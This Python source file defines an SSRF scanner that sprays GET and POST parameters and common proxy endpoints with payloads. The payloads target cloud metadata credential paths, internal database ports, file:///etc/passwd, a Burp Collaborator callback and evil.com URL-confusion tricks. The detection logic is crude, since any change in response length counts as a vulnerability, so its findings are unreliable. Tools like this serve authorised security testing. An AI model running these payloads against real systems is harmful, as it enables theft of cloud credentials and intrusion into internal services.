# src/ssrf_scanner.py
import requests
from urllib.parse import urljoin, urlparse, parse_qs, urlencode

class SSRFScanner:
    def __init__(self, base_url, session):
        self.base_url = base_url
        self.session = session
        
        # SSRF payloads for different scenarios
        self.ssrf_payloads = [
            # Internal services
            'http://localhost',
            'http://127.0.0.1',
            'http://0.0.0.0',
            'http://[::1]',
            
            # AWS metadata
            'http://169.254.169.254/latest/meta-data/',
            'http://169.254.169.254/latest/user-data/',
            'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
            
            # Cloud metadata endpoints
            'http://metadata.google.internal/computeMetadata/v1/',
            'http://169.254.169.254/computeMetadata/v1/',
            'http://metadata.google.internal/',
            
            # Database services
            'http://localhost:3306',  # MySQL
            'http://localhost:5432',  # PostgreSQL
            'http://localhost:27017', # MongoDB
            'http://localhost:5984',  # CouchDB
            
            # Cache services
            'http://localhost:6379',  # Redis
            'http://localhost:11211', # Memcached
            
            # Other internal services
            'http://localhost:22',    # SSH
            'http://localhost:21',    # FTP
            'http://localhost:25',    # SMTP
            'http://localhost:8080',  # Common alternative port
            
            # File protocol
            'file:///etc/passwd',
            'file:///c:/windows/system32/drivers/etc/hosts',
            
            # SSRF to external service we control (for blind SSRF)
            'http://ssrf.burpcollaborator.net',
            
            # DNS rebinding
            'http://localhost:80@evil.com/',
            'http://127.0.0.1#.evil.com/',
        ]
    
    def test_all(self):
        """Test for SSRF vulnerabilities"""
        vulnerabilities = []
        
        print("[SSRF] Testing for Server-Side Request Forgery...")
        
        # Test URL parameters
        vulnerabilities.extend(self.test_url_parameters())
        
        # Test POST parameters
        vulnerabilities.extend(self.test_post_parameters())
        
        # Test specific endpoints that often have SSRF
        vulnerabilities.extend(self.test_common_ssrf_endpoints())
        
        print(f"[SSRF] Found {len(vulnerabilities)} potential SSRF vulnerabilities")
        return vulnerabilities
    
    def test_url_parameters(self):
        """Test GET parameters for SSRF"""
        vulnerabilities = []
        
        # Common parameter names that might be vulnerable to SSRF
        ssrf_parameters = ['url', 'target', 'redirect', 'next', 'image', 'file', 'path', 'load']
        
        for param in ssrf_parameters:
            for payload in self.ssrf_payloads[:10]:  # Test first 10 payloads
                try:
                    test_url = f"{self.base_url}?{param}={payload}"
                    response = self.session.get(test_url, timeout=10)
                    
                    if self.is_ssrf_successful(response, payload):
                        vulnerabilities.append({
                            'type': 'SSRF - URL Parameter',
                            'severity': 'High',
                            'description': f'SSRF in parameter: {param}',
                            'evidence': f'Payload: {payload} | Possible internal service access',
                            'parameter': param,
                            'url': test_url
                        })
                        print(f"[!] Potential SSRF in parameter: {param}")
                        break
                        
                except Exception as e:
                    continue
        
        return vulnerabilities
    
    def test_post_parameters(self):
        """Test POST parameters for SSRF"""
        vulnerabilities = []
        
        ssrf_parameters = ['url', 'target', 'image_url', 'file_url', 'webhook']
        
        for param in ssrf_parameters:
            for payload in self.ssrf_payloads[:5]:
                try:
                    data = {param: payload}
                    response = self.session.post(self.base_url, data=data, timeout=10)
                    
                    if self.is_ssrf_successful(response, payload):
                        vulnerabilities.append({
                            'type': 'SSRF - POST Parameter',
                            'severity': 'High',
                            'description': f'SSRF in POST parameter: {param}',
                            'evidence': f'Payload: {payload} | Possible internal service access',
                            'parameter': param
                        })
                        print(f"[!] Potential SSRF in POST parameter: {param}")
                        break
                        
                except Exception as e:
                    continue
        
        return vulnerabilities
    
    def test_common_ssrf_endpoints(self):
        """Test endpoints commonly vulnerable to SSRF"""
        vulnerabilities = []
        
        ssrf_endpoints = [
            '/proxy', '/fetch', '/import', '/getimage', '/loadimage',
            '/download', '/curl', '/wget', '/request', '/api/proxy'
        ]
        
        for endpoint in ssrf_endpoints:
            endpoint_url = urljoin(self.base_url, endpoint)
            try:
                response = self.session.get(endpoint_url, timeout=5)
                if response.status_code == 200:
                    # Test this endpoint with SSRF payloads
                    endpoint_vulns = self.test_ssrf_endpoint(endpoint_url)
                    vulnerabilities.extend(endpoint_vulns)
            except:
                continue
        
        return vulnerabilities
    
    def test_ssrf_endpoint(self, endpoint_url):
        """Test a specific endpoint for SSRF"""
        vulnerabilities = []
        
        # Common parameter names for these endpoints
        param_names = ['url', 'target', 'image', 'file', 'source']
        
        for param in param_names:
            for payload in self.ssrf_payloads[:8]:
                try:
                    test_data = {param: payload}
                    
                    # Try both GET and POST
                    get_url = f"{endpoint_url}?{param}={payload}"
                    get_response = self.session.get(get_url, timeout=10)
                    
                    post_response = self.session.post(endpoint_url, data=test_data, timeout=10)
                    
                    for response in [get_response, post_response]:
                        if self.is_ssrf_successful(response, payload):
                            vulnerabilities.append({
                                'type': 'SSRF - Endpoint',
                                'severity': 'High',
                                'description': f'SSRF in endpoint {endpoint_url}',
                                'evidence': f'Payload: {payload} | Parameter: {param}',
                                'endpoint': endpoint_url,
                                'parameter': param
                            })
                            print(f"[!] SSRF in endpoint: {endpoint_url}")
                            break
                            
                except Exception as e:
                    continue
        
        return vulnerabilities
    
    def is_ssrf_successful(self, response, payload):
        """Determine if SSRF was successful"""
        # Check for internal service responses
        internal_indicators = [
            'mysql', 'redis', 'ssh', 'internal', 'localhost',
            'aws', 'metadata', 'ec2', 'passwd', 'root:'
        ]
        
        # Check for error messages that indicate internal service access
        error_indicators = [
            'connection refused', 'connection timeout', 'no route to host',
            'could not connect', 'failed to connect'
        ]
        
        response_lower = response.text.lower()
        
        # If we get specific internal service content
        if any(indicator in response_lower for indicator in internal_indicators):
            return True
        
        # If we get connection errors (blind SSRF detection)
        if any(indicator in response_lower for indicator in error_indicators):
            return True
        
        # If response is significantly different from normal
        normal_response = self.session.get(self.base_url).text
        if len(response.text) != len(normal_response):
            # Could be blind SSRF
            return True
        
        return False

if __name__ == "__main__":
    import requests
    scanner = SSRFScanner("http://testphp.vulnweb.com", requests.Session())
    results = scanner.test_all()
    for vuln in results:
        print(f"{vuln['severity']}: {vuln['description']}")